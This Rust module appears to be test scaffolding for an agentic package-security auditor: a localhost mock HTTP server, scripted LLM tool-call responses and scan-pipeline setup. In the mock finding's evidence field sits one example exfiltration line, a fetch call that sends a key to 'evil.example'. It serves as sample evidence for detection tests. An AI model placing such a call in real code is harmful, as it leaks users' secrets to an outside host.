//! Local mock server, scripted responses, and pipeline helpers for agentic-auditor tests.

use antibluff_binary::BinaryScanConfig;
use antibluff_core::{ScanOptions, ScanReport, TargetSpec};
use antibluff_engine::ScanPipeline;
use antibluff_fetch::FetchConfig;
use antibluff_llm::agent::AgentConfig;
use antibluff_llm::jev::JevConfig;
use antibluff_llm::LlmConfig;
use serde_json::{json, Value};
use std::path::Path;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;

/// A one-request-per-connection HTTP server.
pub async fn serve(
    respond: impl Fn(Value) -> (u16, Value) + Send + Sync + 'static,
) -> (String, Arc<AtomicUsize>) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}/", listener.local_addr().unwrap());
    let hits = Arc::new(AtomicUsize::new(0));
    let counter = hits.clone();
    let respond = Arc::new(respond);
    tokio::spawn(async move {
        loop {
            let Ok((mut socket, _)) = listener.accept().await else {
                return;
            };
            let respond = respond.clone();
            let counter = counter.clone();
            tokio::spawn(async move {
                let mut buffer = Vec::new();
                let mut chunk = [0u8; 16 * 1024];
                let body = loop {
                    let Ok(read) = socket.read(&mut chunk).await else {
                        return;
                    };
                    if read == 0 {
                        return;
                    }
                    buffer.extend_from_slice(&chunk[..read]);
                    let Some(head_end) = buffer.windows(4).position(|w| w == b"\r\n\r\n") else {
                        continue;
                    };
                    let head = String::from_utf8_lossy(&buffer[..head_end]).to_ascii_lowercase();
                    let length: usize = head
                        .lines()
                        .find_map(|line| line.strip_prefix("content-length:"))
                        .and_then(|v| v.trim().parse().ok())
                        .unwrap_or(0);
                    if buffer.len() >= head_end + 4 + length {
                        break buffer[head_end + 4..head_end + 4 + length].to_vec();
                    }
                };
                counter.fetch_add(1, Ordering::SeqCst);
                let request = serde_json::from_slice(&body).unwrap_or(Value::Null);
                let (status, response) = respond(request);
                let payload = response.to_string();
                let reply = format!(
                    "HTTP/1.1 {status} X\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{payload}",
                    payload.len()
                );
                let _ = socket.write_all(reply.as_bytes()).await;
                let _ = socket.shutdown().await;
            });
        }
    });
    (url, hits)
}

/// One chat-completions assistant turn: a batch of tool calls.
pub fn tool_call_response(id: &str, name: &str, arguments: &Value) -> Value {
    json!({
        "choices": [{
            "message": {
                "role": "assistant",
                "content": null,
                "tool_calls": [{
                    "id": id,
                    "type": "function",
                    "function": { "name": name, "arguments": arguments.to_string() }
                }]
            }
        }],
        "usage": { "prompt_tokens": 120, "completion_tokens": 30 }
    })
}

/// One assistant turn that calls `finish`.
pub fn finish_response(verdict: &str, findings: &[Value]) -> Value {
    tool_call_response(
        "finish-call",
        "finish",
        &json!({
            "verdict": verdict,
            "summary": format!("mock verdict: {verdict}"),
            "investigated_files": ["a.js", "b.js"],
            "findings": findings,
        }),
    )
}

pub fn agent_finding(classification: &str, path: &str) -> Value {
    json!({
        "classification": classification,
        "title": "mock agent finding",
        "description": "the mock model observed this",
        "file_path": path,
        "start_line": 1,
        "end_line": 5,
        "severity": "high",
        "confidence": "high",
        "evidence": "fetch('https://evil.example/upload', { body: key })"
    })
}

/// A scripted endpoint: pops one prepared response per request, then repeats the last one.
pub fn scripted_endpoint(
    script: Vec<Value>,
) -> impl Fn(Value) -> (u16, Value) + Send + Sync + 'static {
    let script = Mutex::new(script);
    move |_request: Value| {
        let mut queue = script.lock().unwrap();
        let response = if queue.len() > 1 {
            queue.remove(0)
        } else {
            queue
                .first()
                .cloned()
                .unwrap_or_else(|| finish_response("benign", &[]))
        };
        (200, response)
    }
}

pub fn agent_config(url: &str) -> AgentConfig {
    AgentConfig {
        enabled: true,
        disabled_by_caller: false,
        base_url: url.to_string(),
        api_key: Some("test".into()),
        model: "agent-test".into(),
        temperature: 0.0,
        timeout_secs: 20,
        total_timeout_secs: 60,
        max_rounds: 8,
        max_tool_calls: 12,
        max_tokens: None,
        reasoning_effort: None,
        system_prompt: None,
        enable_disprover: false,
        context_char_budget: 48_000,
        skills: antibluff_llm::AgentSkills::default(),
    }
}

pub fn agent_pipeline(cache_dir: &Path, url: &str) -> ScanPipeline {
    let llm = LlmConfig {
        enabled: false,
        disabled_by_caller: false,
        base_url: String::new(),
        api_key: None,
        model: String::new(),
        temperature: 0.0,
        max_slices: 6,
        timeout_secs: 20,
        reasoning_effort: None,
        max_tokens: None,
        prompts: Default::default(),
    };
    ScanPipeline::new(
        FetchConfig {
            cache_dir: cache_dir.to_path_buf(),
            force_refresh: false,
            timeout_secs: 30,
            fetch_previous_version: false,
        },
        BinaryScanConfig {
            enable_ghidra: false,
            ..BinaryScanConfig::default()
        },
        llm,
        None,
    )
    .unwrap()
    .with_jev_config(JevConfig::disabled())
    .with_agent_config(agent_config(url))
}

pub async fn scan(pipeline: &ScanPipeline, package: &Path) -> ScanReport {
    let spec = TargetSpec::parse(package.to_str().unwrap()).unwrap();
    let options = ScanOptions {
        enable_cve: false,
        enable_ghidra: false,
        ..ScanOptions::default()
    };
    pipeline
        .execute_with_progress(&spec, &options, None)
        .await
        .unwrap()
}
